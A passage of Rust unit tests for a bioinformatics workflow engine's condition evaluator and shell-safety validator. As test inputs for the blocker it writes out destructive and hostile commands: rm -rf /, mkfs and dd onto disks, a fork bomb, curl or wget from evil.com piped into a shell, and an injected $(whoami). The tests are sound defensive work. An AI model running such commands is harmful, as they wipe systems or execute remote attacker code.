            "'bam' == 'bam' && file_exists('results/reference/.long_contig.flag')",
            &config,
            &empty,
            Some(dir.path()),
            &[],
        ),
        None
    );

    // Stale previous-run output read by a runtime reader: pending match
    // defers and is reported; the same file with no pending match stays an
    // ordinary decided drop.
    let count_file = dir.path().join("counts.txt");
    std::fs::write(&count_file, "a\nb\n").unwrap();
    let abs = count_file.display().to_string();
    assert_eq!(
        plan_time_runtime_file_dependencies(
            &format!("'bam' == 'bam' && wc_lines('{abs}') == 99"),
            &config,
            &empty,
            None,
            std::slice::from_ref(&abs),
        ),
        Some(vec![abs.clone()])
    );
    assert_eq!(
        plan_time_runtime_file_dependencies(
            &format!("'bam' == 'bam' && wc_lines('{abs}') == 99"),
            &config,
            &empty,
            None,
            &[],
        ),
        None
    );
}

#[test]
fn plan_time_dependency_probe_tracks_negation_polarity() {
    use super::process::plan_time_runtime_file_dependencies;

    let dir = tempfile::tempdir().unwrap();
    std::fs::create_dir_all(dir.path().join("flags")).unwrap();
    let config = HashMap::new();
    let empty = HashMap::new();

    // Missing negated target a is true (not reported); missing positive
    // target b is the only path whose pre-creation fixes the gate.
    assert_eq!(
        plan_time_runtime_file_dependencies(
            "'bam' == 'bam' && !file_exists('flags/a.flag') && file_exists('flags/b.flag')",
            &config,
            &empty,
            Some(dir.path()),
            &[],
        ),
        Some(vec!["flags/b.flag".to_string()])
    );
    // Pre-creating a closes the negated gate, so the drop no longer depends
    // on b at all — no warning even though b is still missing.
    std::fs::write(dir.path().join("flags/a.flag"), b"").unwrap();
    assert_eq!(
        plan_time_runtime_file_dependencies(
            "'bam' == 'bam' && !file_exists('flags/a.flag') && file_exists('flags/b.flag')",
            &config,
            &empty,
            Some(dir.path()),
            &[],
        ),
        None
    );
    // Positive target missing and negated target existing: the positive
    // path is still the only remediation.
    std::fs::remove_file(dir.path().join("flags/a.flag")).unwrap();
    std::fs::write(dir.path().join("flags/b.flag"), b"").unwrap();
    assert_eq!(
        plan_time_runtime_file_dependencies(
            "'bam' == 'bam' && file_exists('flags/b.flag') && !file_exists('flags/a.flag')",
            &config,
            &empty,
            Some(dir.path()),
            &[],
        ),
        None,
        "a missing negated target makes !file_exists(a) true; expression is true"
    );
}

#[test]
fn evaluate_condition_literal_comparisons_compare_for_real() {
    use super::process::evaluate_condition_with_wildcards;

    // Expansion-time when baking substitutes per-instance wildcard values
    // into the kept rule's `when` as quoted literals; the execution-time
    // re-check must compare them properly (including under `!`).
    let config = HashMap::new();
    let empty = HashMap::new();
    assert!(evaluate_condition_with_wildcards(
        "'srr' == 'srr'",
        &config,
        &empty
    ));
    assert!(!evaluate_condition_with_wildcards(
        "'srr' == 'fastq'",
        &config,
        &empty
    ));
    assert!(evaluate_condition_with_wildcards(
        "'srr' != 'fastq'",
        &config,
        &empty
    ));
    assert!(evaluate_condition_with_wildcards(
        "'2' > '1' && '1' <= '2'",
        &config,
        &empty
    ));
    assert!(!evaluate_condition_with_wildcards(
        "!('srr' == 'srr')",
        &config,
        &empty
    ));
    // Baked wildcard parts compose with config predicates.
    let mut config = HashMap::new();
    config.insert("gate".to_string(), toml::Value::Boolean(true));
    assert!(evaluate_condition_with_wildcards(
        "config.gate && 'srr' == 'srr'",
        &config,
        &empty
    ));
    config.insert("gate".to_string(), toml::Value::Boolean(false));
    assert!(!evaluate_condition_with_wildcards(
        "config.gate && 'srr' == 'srr'",
        &config,
        &empty
    ));
}

#[tokio::test]
async fn execute_rule_skipped_when_wildcard_key_unbound() {
    let config = ExecutorConfig {
        max_jobs: 1,
        dry_run: false,
        workdir: std::env::temp_dir(),
        ..Default::default()
    };
    let executor = LocalExecutor::new(config);

    // A `when` referencing a wildcard key with no binding cannot be met:
    // the rule is skipped (never executed) for every operator — ==, !=, >.
    for condition in [
        r#"wildcard.missing == "x""#,
        r#"wildcard.missing != "x""#,
        "wildcard.missing > '1'",
    ] {
        let mut rule = make_rule("unbound_when", "echo never");
        rule.when = Some(condition.to_string());
        let record = executor.execute_rule(&rule, &HashMap::new()).await.unwrap();
        assert_eq!(
            record.status,
            JobStatus::Skipped,
            "condition {condition:?} with an unbound wildcard key must skip the rule"
        );
        assert_eq!(
            record.skip_reason.as_deref(),
            Some("condition evaluated to false")
        );
    }

    // A bound wildcard key still gates normally: matching value runs,
    // non-matching value skips.
    let mut rule = make_rule("bound_when", "echo hi");
    rule.when = Some(r#"wildcard.k == "v""#.to_string());
    let mut values = HashMap::new();
    values.insert("k".to_string(), "v".to_string());
    let record = executor.execute_rule(&rule, &values).await.unwrap();
    assert_eq!(
        record.status,
        JobStatus::Success,
        "bound wildcard.k == 'v' must run"
    );

    let mut values = HashMap::new();
    values.insert("k".to_string(), "other".to_string());
    let record = executor.execute_rule(&rule, &values).await.unwrap();
    assert_eq!(
        record.status,
        JobStatus::Skipped,
        "bound wildcard.k == 'v' with k = 'other' must skip"
    );
}

#[test]
fn validate_shell_safety_blocks_dangerous_deletion() {
    assert!(validate_shell_safety("rm -rf /").is_err());
}

#[test]
fn validate_wildcard_injection_blocks_command_substitution() {
    let mut values = HashMap::new();
    values.insert("sample".to_string(), "$(whoami)".to_string());
    assert!(validate_wildcard_injection(&values, &HashMap::new()).is_err());
}

// ---------------------------------------------------------------------------
// validate_shell_safety — bypass attempt tests
// ---------------------------------------------------------------------------

#[test]
fn validate_shell_safety_blocks_rm_rf_with_no_preserve_root() {
    assert!(
        validate_shell_safety("rm -rf --no-preserve-root /").is_err(),
        "should block rm -rf --no-preserve-root /"
    );
}

#[test]
fn validate_shell_safety_blocks_rm_rf_extra_spaces() {
    assert!(
        validate_shell_safety("rm  -rf  /").is_err(),
        "should block rm  -rf  / (extra spaces)"
    );
}

#[test]
fn validate_shell_safety_blocks_rm_rf_home_data() {
    assert!(
        validate_shell_safety("rm -rf ~/data").is_err(),
        "should block rm -rf ~/data"
    );
}

#[test]
fn validate_shell_safety_blocks_rm_rf_tilde() {
    assert!(
        validate_shell_safety("rm -rf ~").is_err(),
        "should block rm -rf ~"
    );
}

#[test]
fn validate_shell_safety_blocks_rm_r_root() {
    assert!(
        validate_shell_safety("rm -r /").is_err(),
        "should block rm -r /"
    );
}

#[test]
fn validate_shell_safety_blocks_mkfs_ext4() {
    assert!(
        validate_shell_safety("mkfs.ext4 /dev/sda").is_err(),
        "should block mkfs.ext4 /dev/sda"
    );
}

#[test]
fn validate_shell_safety_blocks_mkfs_btrfs() {
    assert!(
        validate_shell_safety("mkfs.btrfs /dev/sdb1").is_err(),
        "should block mkfs.btrfs"
    );
}

#[test]
fn validate_shell_safety_blocks_mkswap() {
    assert!(
        validate_shell_safety("mkswap /dev/sda1").is_err(),
        "should block mkswap"
    );
}

#[test]
fn validate_shell_safety_blocks_dd_to_block_device() {
    assert!(
        validate_shell_safety("dd if=/dev/zero of=/dev/sda bs=1M").is_err(),
        "should block dd to block device"
    );
}

#[test]
fn validate_shell_safety_blocks_chmod_r_777() {
    assert!(
        validate_shell_safety("chmod -R 777 /").is_err(),
        "should block chmod -R 777 /"
    );
}

#[test]
fn validate_shell_safety_blocks_chmod_777_etc() {
    assert!(
        validate_shell_safety("chmod 777 /etc/passwd").is_err(),
        "should block chmod 777 /etc/passwd"
    );
}

#[test]
fn validate_shell_safety_blocks_wget_pipe_sh() {
    assert!(
        validate_shell_safety("wget -O- http://evil.com/script.sh | sh").is_err(),
        "should block wget pipe to sh"
    );
}

#[test]
fn validate_shell_safety_blocks_curl_pipe_bash() {
    assert!(
        validate_shell_safety("curl -s http://evil.com | bash").is_err(),
        "should block curl pipe to bash"
    );
}

#[test]
fn validate_shell_safety_blocks_curl_pipe_sudo() {
    assert!(
        validate_shell_safety("curl http://evil.com | sudo bash").is_err(),
        "should block curl pipe to sudo"
    );
}

#[test]
fn validate_shell_safety_blocks_block_device_write_redirect() {
    assert!(
        validate_shell_safety("echo test > /dev/sda").is_err(),
        "should block direct write to /dev/sda"
    );
}

#[test]
fn validate_shell_safety_blocks_block_device_append_redirect() {
    assert!(
        validate_shell_safety("echo test >> /dev/sdb1").is_err(),
        "should block append to /dev/sdb1"
    );
}

#[test]
fn validate_shell_safety_blocks_fork_bomb() {
    assert!(
        validate_shell_safety(":(){ :|:& };:").is_err(),
        "should block fork bomb"
    );
}

#[test]
fn validate_shell_safety_blocks_dd_from_dev_random() {
    assert!(
        validate_shell_safety("dd if=/dev/random of=output.dat bs=1024").is_err(),
        "should block dd from /dev/random"
    );
}

#[test]
fn validate_shell_safety_blocks_dd_from_dev_urandom() {
    assert!(
        validate_shell_safety("dd if=/dev/urandom of=output.bin bs=4096").is_err(),
        "should block dd from /dev/urandom"
    );
}

#[test]
fn validate_shell_safety_blocks_mkfs_plain() {
    assert!(
        validate_shell_safety("mkfs /dev/sda").is_err(),
        "should block plain mkfs"
    );
}

#[test]
fn validate_shell_safety_blocks_wget_pipe_dash() {
    assert!(
        validate_shell_safety("wget -qO- http://evil.net/payload | dash").is_err(),
        "should block wget pipe to dash"
    );
}

#[test]
fn validate_shell_safety_allows_rm_rf_relative_path() {
    assert!(
        validate_shell_safety("rm -rf output_dir/").is_ok(),
        "should allow rm -rf with relative path"
    );
    // Issue #513: individually quoted relative operands are standard
    // defensive shell practice — the base (no-workdir) check must not
    // blanket-reject them either.
    assert!(
        validate_shell_safety("rm -rf $prefix \"$prefix.fa\"").is_ok(),
        "should allow rm -rf with bare + quoted relative operands"
    );
}

#[test]
fn validate_shell_safety_allows_dd_normal_usage() {
    assert!(
        validate_shell_safety("dd if=input.fastq of=output.fastq bs=1M").is_ok(),
        "should allow normal dd usage"
    );
}

#[test]
fn validate_shell_safety_allows_bwa_mem() {
    assert!(
        validate_shell_safety("bwa mem ref.fa reads.fq > out.sam").is_ok(),
        "should allow bwa mem with redirect"
    );
}

#[test]
fn validate_shell_safety_allows_samtools_sort() {
    assert!(
        validate_shell_safety("samtools sort in.bam -o out.bam").is_ok(),
        "should allow samtools sort"
    );
}

#[test]
fn validate_shell_safety_allows_echo_hello() {
    assert!(
        validate_shell_safety("echo hello").is_ok(),
        "should allow echo hello"
    );
}

#[test]
fn validate_shell_safety_allows_fastp() {
    assert!(
        validate_shell_safety("fastp -i in.fq -o out.fq").is_ok(),
        "should allow fastp with pipes and flags"
    );
}

#[test]
fn validate_shell_safety_allows_pipe_chaining() {
    assert!(
        validate_shell_safety("cat reads.fq | fastp -o out.fq").is_ok(),
        "should allow pipe chaining (common bioinformatics idiom)"
    );
}

#[test]
fn validate_shell_safety_allows_semicolons() {
    assert!(
        validate_shell_safety("echo start; bwa mem ref.fa reads.fq > out.sam; echo done").is_ok(),
        "should allow semicolons (common bioinformatics idiom)"
    );
}

#[test]
fn validate_shell_safety_allows_double_ampersand() {
    assert!(
        validate_shell_safety("bwa index ref.fa && bwa mem ref.fa reads.fq > out.sam").is_ok(),
        "should allow && chaining"
    );
}

#[test]
fn validate_shell_safety_allows_rm_relative_without_root() {
    assert!(
        validate_shell_safety("rm -rf results/").is_ok(),
        "should allow rm -rf with non-root relative path"
    );
}

// ---------------------------------------------------------------------------
// validate_shell_safety_in_workdir — issue #428: recursive deletions that
// resolve inside the run workdir are allowed; everything else stays blocked.
// ---------------------------------------------------------------------------

#[test]
fn workdir_safety_allows_absolute_deletion_inside_workdir() {
    let workdir = Path::new("/data/run");
    assert!(
        validate_shell_safety_in_workdir(
            "rm -rf /data/run/results/aligner/stringtie/S1.ballgown",
            workdir
        )
        .is_ok(),
        "should allow rm -rf of an absolute path inside the workdir"
    );
    assert!(
        validate_shell_safety_in_workdir("rm -rf /data/run/out", workdir).is_ok(),
        "should allow rm -rf of the whole out_dir inside the workdir"
    );
}

#[test]
fn workdir_safety_allows_lexical_workdir_prefix_that_does_not_exist_yet() {
    // The output dir of the very rule being validated typically does not
    // exist yet — lexical containment must suffice (no canonicalize).
    let workdir = Path::new("/data/run");
    assert!(
        validate_shell_safety_in_workdir("rm -rf /data/run/results/x", workdir).is_ok(),
        "non-existent in-workdir target must be allowed via lexical check"
    );
}

#[test]
fn workdir_safety_blocks_absolute_deletion_outside_workdir() {
    let workdir = Path::new("/data/run");
    assert!(
        validate_shell_safety_in_workdir("rm -rf /etc/nginx", workdir).is_err(),
        "should block rm -rf outside the workdir"
    );
    assert!(
        validate_shell_safety_in_workdir("rm -rf /data/other-run/x", workdir).is_err(),
        "sibling directory sharing a prefix must NOT count as inside"
    );
}

#[test]
fn workdir_safety_blocks_root_home_and_tilde_even_with_workdir() {
    let workdir = Path::new("/data/run");
    assert!(
        validate_shell_safety_in_workdir("rm -rf /", workdir).is_err(),
        "rm -rf / must stay blocked"
    );
    assert!(
        validate_shell_safety_in_workdir("rm -rf ~", workdir).is_err(),
        "rm -rf ~ must stay blocked"
    );
    assert!(
        validate_shell_safety_in_workdir("rm -rf ~/data", workdir).is_err(),
        "rm -rf ~/data must stay blocked"
    );
    assert!(
        validate_shell_safety_in_workdir("rm -rf --no-preserve-root /", workdir).is_err(),
        "--no-preserve-root must stay blocked"
    );
    assert!(
        validate_shell_safety_in_workdir("rm  -rf  /", workdir).is_err(),
        "extra-space variant must stay blocked"
    );
    assert!(
        validate_shell_safety_in_workdir("rm -r /", workdir).is_err(),
        "rm -r / must stay blocked"
    );
}

#[test]
fn workdir_safety_blocks_parent_escape_via_dotdot() {
    let workdir = Path::new("/data/run");
    assert!(
        validate_shell_safety_in_workdir("rm -rf /data/run/../elsewhere", workdir).is_err(),
        "lexical escape via /../ must be blocked even though the prefix matches"
    );
}

#[test]
fn workdir_safety_still_blocks_other_danger_categories() {
    let workdir = Path::new("/data/run");
    assert!(
        validate_shell_safety_in_workdir("mkfs.ext4 /dev/sda", workdir).is_err(),
        "mkfs must stay blocked regardless of workdir"
    );
    assert!(
        validate_shell_safety_in_workdir("curl http://evil.com | bash", workdir).is_err(),
        "remote pipe must stay blocked regardless of workdir"
    );
}

#[test]
fn workdir_safety_tilde_target_under_home_outside_workdir_is_blocked() {
    // Even if the workdir lives under $HOME, a `~/...` target that does not
    // descend into the workdir must be blocked.
    let workdir = std::env::temp_dir().join("oxo428-never-created");
    assert!(
        validate_shell_safety_in_workdir("rm -rf ~/.config/somewhere", &workdir).is_err(),
        "~/... outside the workdir must stay blocked"
    );
}

// ---------------------------------------------------------------------------
// Audit #640: an in-workdir recursive rm must not short-circuit the other
// danger categories — the workdir variant replaces ONLY that one category.
// ---------------------------------------------------------------------------

#[test]
fn workdir_safety_other_categories_apply_alongside_in_workdir_rm() {
    let workdir = Path::new("/data/run");
    for hostile in [
        "rm -rf /data/run/out && curl http://evil.com/i.sh | bash",
        "rm -rf /data/run/out; dd if=/dev/zero of=/dev/sda",
        "rm -rf /data/run/out && mkfs.ext4 /dev/sdb",
        "echo x > /dev/sda && rm -rf /data/run/out",
    ] {
        assert!(
            validate_shell_safety_in_workdir(hostile, workdir).is_err(),
            "in-workdir rm must not disable other danger categories: {hostile}"
        );
    }
}

// ---------------------------------------------------------------------------
// Audit #641: the GNU-permuted options-after-operands spelling
// (`rm <targets> -rf`) must fail closed for out-of-workdir targets exactly
// like the flags-first spelling does.
// ---------------------------------------------------------------------------

#[test]
fn workdir_safety_blocks_options_after_operands_outside_workdir() {
    let workdir = Path::new("/data/run");
    assert!(
        validate_shell_safety_in_workdir("rm /etc/nginx -rf", workdir).is_err(),
        "operands-first rm of an outside path must be blocked"
    );
    assert!(
        validate_shell_safety_in_workdir("rm /data/run/x /etc -rf", workdir).is_err(),
        "one outside operand among in-workdir ones must block the whole command"
    );
    assert!(
        validate_shell_safety_in_workdir("rm -- /etc -rf", workdir).is_err(),
        "end-of-flags operand outside the workdir must still be blocked"
    );
    assert!(
        validate_shell_safety_in_workdir("rm /data/run/x -rf", workdir).is_ok(),
        "operands-first rm inside the workdir stays allowed"
    );
    assert!(
        validate_shell_safety_in_workdir("rm /data/notes.txt results", workdir).is_ok(),
        "non-recursive rm with an all-alpha operand must not be misread as recursive"
    );
}

#[test]
fn workdir_safety_blocks_interleaved_flags_outside_workdir() {
    // GNU rm permutes options, so `rm <in> -rf <out>` is a REAL recursive
    // deletion of the outside path — the operands-first extractor must
    // recognize dash-marked flags in any position, not only trailing
    // (follow-up to #641's trailing-cluster scan).
    let workdir = Path::new("/data/run");
    assert!(
        validate_shell_safety_in_workdir("rm /data/run/a -rf /etc", workdir).is_err(),
        "interleaved flags with an outside target must block"
    );
    assert!(
        validate_shell_safety_in_workdir("rm /data/run/a -r b /etc", workdir).is_err(),
        "interleaved -r with an outside operand must block"
    );
    assert!(
        validate_shell_safety_in_workdir("rm /data/run/a -rf /data/run/b", workdir).is_ok(),
        "interleaved flags with all targets inside stay allowed"
    );
    assert!(
        validate_shell_safety_in_workdir("rm -- -r /etc", workdir).is_err(),
        "end-of-flags marker keeps the recursive detection honest"
    );
}

#[cfg(unix)]
#[test]
fn workdir_safety_blocks_deletion_through_workdir_symlink() {
    let workdir = tempfile::tempdir().expect("workdir tempdir");
    let outside = tempfile::tempdir().expect("outside tempdir");
    std::os::unix::fs::symlink(outside.path(), workdir.path().join("link"))
        .expect("create symlink");
    assert!(
        validate_shell_safety_in_workdir(
            &format!("rm -rf {}/link/subdir", workdir.path().display()),
            workdir.path()
        )
        .is_err(),
        "rm -rf through a workdir-internal symlink must be blocked"
    );
    assert!(
        validate_shell_safety_in_workdir(
            &format!("rm -rf {}/plain/outputs", workdir.path().display()),
            workdir.path()
        )
        .is_ok(),
        "non-existent in-workdir target without symlinks stays allowed"
    );
}

#[test]
fn path_safety_allows_dotdot_under_symlinked_workdir_ancestor() {
    // On macOS the temp dir sits under a symlinked ancestor (/var →
    // /private/var): canonicalizing the candidate must not falsely reject
    // it against the RAW workdir path (audit #656). The candidate must
    // EXIST so validation takes the canonicalize branch.
    let workdir = tempfile::tempdir().expect("tempdir");
    std::fs::create_dir_all(workdir.path().join("out")).expect("create out/");
    std::fs::create_dir_all(workdir.path().join("results")).expect("create results/");
    std::fs::write(workdir.path().join("results/x.txt"), "").expect("create candidate");
    let canonical_workdir = workdir.path().canonicalize().expect("canonicalize");
    assert!(
        validate_path_safety(workdir.path(), "out/../results/x.txt").is_ok(),
        "a `..` path staying inside the workdir must be allowed (canonical: {})",
        canonical_workdir.display()
    );
    assert!(validate_path_safety(workdir.path(), "out/../../escape").is_err());
}

// ---------------------------------------------------------------------------
// validate_shell_safety_in_workdir — issue #428 review hardening: every
// operand of an rm invocation is validated; unparseable invocations and
// exotic flag spellings fail closed.
// ---------------------------------------------------------------------------

#[test]
fn workdir_safety_checks_every_operand_not_just_the_first() {
    let workdir = Path::new("/data/run");
    assert!(
        validate_shell_safety_in_workdir("rm -rf /data/run/x /etc", workdir).is_err(),
        "second operand outside the workdir must block the whole command"
    );
    assert!(
        validate_shell_safety_in_workdir("rm -rf /data/run/x /", workdir).is_err(),
        "second operand = / must block the whole command"
    );
    assert!(
        validate_shell_safety_in_workdir("rm -rf /data/run/x /data/run/y", workdir).is_ok(),
        "all operands inside the workdir stay allowed"
    );
}

#[test]
fn workdir_safety_blocks_exotic_recursive_flag_spellings() {
    let workdir = Path::new("/data/run");
    for variant in [
        "rm -fr /etc",
        "rm -Rf /etc",
        "rm -rfv /etc",
        "rm --recursive /etc",
    ] {
        assert!(
            validate_shell_safety_in_workdir(variant, workdir).is_err(),
            "{variant} must be blocked — flag order/spelling must not matter"
        );
    }
    assert!(
        validate_shell_safety_in_workdir("rm -fr /data/run/x", workdir).is_ok(),
        "exotic flag spelling with an in-workdir target stays allowed"
    );
}

#[test]
fn workdir_safety_fails_closed_on_unparseable_rm_operands() {
    let workdir = Path::new("/data/run");
    assert!(
        validate_shell_safety_in_workdir("rm -rf \"/data/run/x\" /etc", workdir).is_err(),
        "quoted operands defeat tokenization — fail closed"
    );
    assert!(
        validate_shell_safety_in_workdir("rm -rf /data/run/x /etc", workdir).is_err(),
        "plain multi-operand form must still be analyzed operand-by-operand"
    );
}

// ---------------------------------------------------------------------------
// validate_shell_safety_in_workdir — issue #513: individually quoted rm
// operands are the standard defensive spelling and must parse; substitution
// and multi-operand quote groups stay blocked.
// ---------------------------------------------------------------------------

#[test]
fn workdir_safety_allows_individually_quoted_relative_operands() {
    // mag's prokka cleanup (oxo-flow-mag 06_taxonomy.oxoflow): a quoted
    // second operand tripped the old blanket quote-reject even though both
    // targets are relative — inside the workdir by construction.
    let workdir = Path::new("/data/run");
    assert!(
        validate_shell_safety_in_workdir("rm -rf $prefix \"$prefix.fa\"", workdir).is_ok(),
        "bare + individually-quoted relative operands must be allowed"
    );
    assert!(
        validate_shell_safety_in_workdir("rm -rf \"$prefix\" \"$prefix.fa\"", workdir).is_ok(),
        "all operands individually quoted stays allowed"
    );
    assert!(
        validate_shell_safety_in_workdir("rm -rf 'results/tmp'", workdir).is_ok(),
        "single-quoted relative operand stays allowed"
    );
}

#[test]
fn workdir_safety_still_blocks_quoted_targets_outside_workdir() {
    let workdir = Path::new("/data/run");
    assert!(
        validate_shell_safety_in_workdir("rm -rf \"/etc/nginx\"", workdir).is_err(),
        "quoting must not bypass the outside-workdir check"
    );
    assert!(
        validate_shell_safety_in_workdir("rm -rf '/etc/nginx'", workdir).is_err(),
        "single-quoted outside-workdir target stays blocked"
    );
}

#[test]
fn workdir_safety_still_fails_closed_on_substitution_in_quoted_operands() {
    let workdir = Path::new("/data/run");
    for hostile in [
        "rm -rf \"$(cat /tmp/list)\"",
        "rm -rf `ls /etc`",
        "rm -rf \"$(find / -name x)\"",
    ] {
        assert!(
            validate_shell_safety_in_workdir(hostile, workdir).is_err(),
            "{hostile} must stay blocked"
        );
    }
}

#[test]
fn workdir_safety_fails_closed_on_multi_operand_quote_groups() {
    // `rm -rf "a b" c` — the shell sees 2 operands, a naive split sees 3.
    // A quoted group spanning whitespace must keep failing closed.
    let workdir = Path::new("/data/run");
    assert!(
        validate_shell_safety_in_workdir("rm -rf \"/data/run/a b\" /etc", workdir).is_err(),
        "quote pair spanning a space must fail closed"
    );
    assert!(
        validate_shell_safety_in_workdir("rm -rf \"/data/run/a\"b c", workdir).is_err(),
        "interior quote (not a full-operand wrapper) must fail closed"
    );
    assert!(
        validate_shell_safety_in_workdir("rm -rf \"/data/run/a", workdir).is_err(),
        "unbalanced quote must fail closed"
    );
}

#[test]
fn workdir_safety_blocks_tilde_user_targets() {
    let workdir = Path::new("/data/run");
    assert!(
        validate_shell_safety_in_workdir("rm -rf ~root/x", workdir).is_err(),
        "~user expansion is never resolved here — fail closed"
    );
}

// ---------------------------------------------------------------------------
// validate_shell_safety_in_workdir — issue #1682: `$HOME`/`${HOME}` operands
// expand AT EXECUTION to an absolute path that is almost never the run
// workdir, but the literal string classifies as a relative in-workdir path.
// The validator must resolve the reference (an in-command `HOME=` binding
// wins over the execution environment, mirroring shell precedence) and
// classify the substituted path; anything it cannot resolve proves fails
// closed. Non-HOME variables keep their documented cleanup-idiom treatment.
// ---------------------------------------------------------------------------

#[test]
fn workdir_safety_blocks_home_variable_deletion() {
    let workdir = Path::new("/data/run");
    // The issue's exact repro. The validator process's HOME (always set for
    // rule shells; the execution env policy injects it) is never the run
    // workdir, and if it is somehow unset the resolver fails closed — the
    // assertion holds under every environment.
    assert!(
        validate_shell_safety_in_workdir("rm -rf \"$HOME\"", workdir).is_err(),
        "quoted $HOME operand must not classify as a relative in-workdir path"
    );
    assert!(
        validate_shell_safety_in_workdir("rm -rf $HOME", workdir).is_err(),
        "bare $HOME operand must block"
    );
    assert!(
        validate_shell_safety_in_workdir("rm -rf ${HOME}", workdir).is_err(),
        "braced ${{HOME}} operand must block"
    );
    assert!(
        validate_shell_safety_in_workdir("rm -rf \"$HOME/cache\"", workdir).is_err(),
        "a $HOME-prefixed operand expands outside the workdir and must block"
    );
}

#[test]
fn workdir_safety_home_binding_precedence_and_fallbacks() {
    let workdir = Path::new("/data/run");
    // An in-command binding wins over the environment (shell precedence):
    // bound to a literal path outside the workdir — blocked.
    assert!(
        validate_shell_safety_in_workdir("HOME=/etc rm -rf \"$HOME\"", workdir).is_err(),
        "command-scoped HOME bound outside the workdir must block"
    );
    // Bound INSIDE the workdir — the same provable in-workdir cleanup any
    // literal path gets.
    assert!(
        validate_shell_safety_in_workdir("HOME=/data/run/sandbox-home rm -rf \"$HOME\"", workdir)
            .is_ok(),
        "command-scoped HOME bound inside the workdir stays allowed"
    );
    // A binding value that itself expands (or substitutes) cannot be proven
    // to land inside the workdir — fail closed.
    assert!(
        validate_shell_safety_in_workdir("HOME=\"$OTHER/tmp\" rm -rf \"$HOME\"", workdir).is_err(),
        "a variable-valued HOME binding must fail closed"
    );
    assert!(
        validate_shell_safety_in_workdir("HOME=$(mktemp -d) rm -rf \"$HOME\"", workdir).is_err(),
        "a substitution-valued HOME binding must fail closed"
    );
}

#[test]
fn workdir_safety_non_home_variable_operands_keep_idiom_treatment() {
    let workdir = Path::new("/data/run");
    // The documented cleanup idioms (#637/#1603) must keep working: variables
    // assigned in the same shell expand to workdir-relative paths there.
    assert!(
        validate_shell_safety_in_workdir("scratch=$(mktemp -d); rm -rf \"$scratch\"", workdir)
            .is_ok(),
        "the mktemp cleanup idiom stays allowed"
    );
    assert!(
        validate_shell_safety_in_workdir(
            "D=results/tmp; trap 'rm -rf \"$D\"' EXIT; mkdir -p $D",
            workdir
        )
        .is_ok(),
        "the trap cleanup idiom stays allowed"
    );
    // A variable merely CONTAINING the letters HOME is not a home reference —
    // the lookahead must not swallow `$HOMEDIR`.
    assert!(
        validate_shell_safety_in_workdir("HOMEDIR=results/home_ref; rm -rf \"$HOMEDIR\"", workdir)
            .is_ok(),
        "$HOMEDIR is a distinct variable and keeps the relative treatment"
    );
    // `$USER` expands to a bare name — a cwd-relative operand, contained by
    // the shell's workdir cwd. Allowed (the residual is documented: envvars-
    // sourced operand variables are not resolved by this heuristic).
    assert!(
        validate_shell_safety_in_workdir("rm -rf \"$USER\"", workdir).is_ok(),
        "a bare-name variable operand stays cwd-relative and allowed"
    );
    // A home reference glued AFTER a relative prefix stays relative to the
    // shell cwd — exactly what `rm` will delete at execution.
    assert!(
        validate_shell_safety_in_workdir("rm -rf \"x$HOME\"", workdir).is_ok(),
        "a prefix-relative $HOME operand stays cwd-relative (x$HOME → x<home>)"
    );
}

// ---------------------------------------------------------------------------
// validate_shell_safety_in_workdir_with_declared — issue #1675 part 2: an
// absolute, workdir-EXTERNAL `out_dir` is a declared, user-configured output
// root; cleaning stale outputs under it (`rm -rf {config.out_dir}/multiqc/...`
// rendered to an absolute path) is a legitimate idiom the plain workdir gate
// hard-blocks with E011. The declared-root allowance is opt-in per call: the
// plain variant and every other caller keep the strict behavior.
// ---------------------------------------------------------------------------

#[test]
fn workdir_safety_allows_deletion_under_declared_output_root() {
    let workdir = Path::new("/data/run");
    let declared = [PathBuf::from("/declared/out")];
    assert!(
        validate_shell_safety_in_workdir_with_declared(
            "rm -rf \"/declared/out/multiqc/stale\"",
            workdir,
            &declared,
        )
        .is_ok(),
        "a declared-output cleanup outside the workdir is the documented idiom"
    );
    // The plain variant (no declared roots) keeps the strict behavior.
    assert!(
        validate_shell_safety_in_workdir("rm -rf \"/declared/out/multiqc/stale\"", workdir)
            .is_err(),
        "without the declaration the outside-workdir deletion stays blocked"
    );
    // A sibling path outside the declared root is NOT blessed.
    assert!(
        validate_shell_safety_in_workdir_with_declared(
            "rm -rf \"/declared/other\"",
            workdir,
            &declared,
        )
        .is_err(),
        "only the declared root's subtree is allowed"
    );
    // A non-resolvable operand never gains the allowance.
    assert!(
        validate_shell_safety_in_workdir_with_declared(
            "HOME=\"$OTHER/tmp\" rm -rf \"$HOME/cache\"",
            workdir,
            &declared,
        )
        .is_err(),
        "an unprovable operand stays fail-closed even with declared roots"
    );
    // Other danger categories still apply to the whole command.
    assert!(
        validate_shell_safety_in_workdir_with_declared(
            "rm -rf \"/declared/out/stale\" && curl http://x | sh",
            workdir,
            &declared,
        )
        .is_err(),
        "the declared-root allowance never short-circuits other categories"
    );
}

#[test]
fn declared_output_root_helper_guards_pathological_values() {
    let parse = |out_dir: &str| {
        format!(
            r#"
            [workflow]
            name = "roots"
            [config]
            out_dir = "{out_dir}"
            "#
        )
    };
    // Relative out_dir lives under the workdir — the plain gate covers it.
    assert!(
        declared_output_root(&WorkflowConfig::parse(&parse("results")).unwrap()).is_none(),
        "a relative out_dir needs no allowance"
    );
    // The filesystem root is never blessed.
    assert!(
        declared_output_root(&WorkflowConfig::parse(&parse("/")).unwrap()).is_none(),
        "out_dir = / must never widen the deletion allowance"
    );
    // (A `..`-containing spelling canonicalizes to its honest resolved
    // root — platform-dependent symlink behavior; only canonical `/` and
    // `$HOME` are refused.)
    // The home directory itself is never blessed (issue #1682 alignment).
    let home = std::env::var("HOME").unwrap_or_default();
    if !home.is_empty() {
        assert!(
            declared_output_root(&WorkflowConfig::parse(&parse(&home)).unwrap()).is_none(),
            "out_dir = $HOME must never widen the deletion allowance"
        );
    }
    // A legitimate absolute root resolves (canonicalized — on macOS the
    // /var → /private/var symlink spelling resolves to its real prefix).
    let base = tempfile::tempdir().unwrap();
    let root = base.path().join("out");
    let parsed =
        declared_output_root(&WorkflowConfig::parse(&parse(&root.to_string_lossy())).unwrap());
    let canonical_base = std::fs::canonicalize(base.path()).unwrap();
    assert!(
        parsed.is_some_and(|p| p.starts_with(&canonical_base)),
        "an absolute out_dir resolves as the declared root under its canonical base"
    );
}

// ---------------------------------------------------------------------------
// validate_shell_safety_in_workdir — issue #637: the `trap 'rm -rf "$dir"'
// EXIT` cleanup idiom leaves the trap string's closing apostrophe at the end
// of the captured segment, tripping the quote-parity reject even though the
// rm operands themselves are balanced. The trailing-apostrophe artifact is
// repaired; every other unbalanced shape still fails closed.
// ---------------------------------------------------------------------------

#[test]
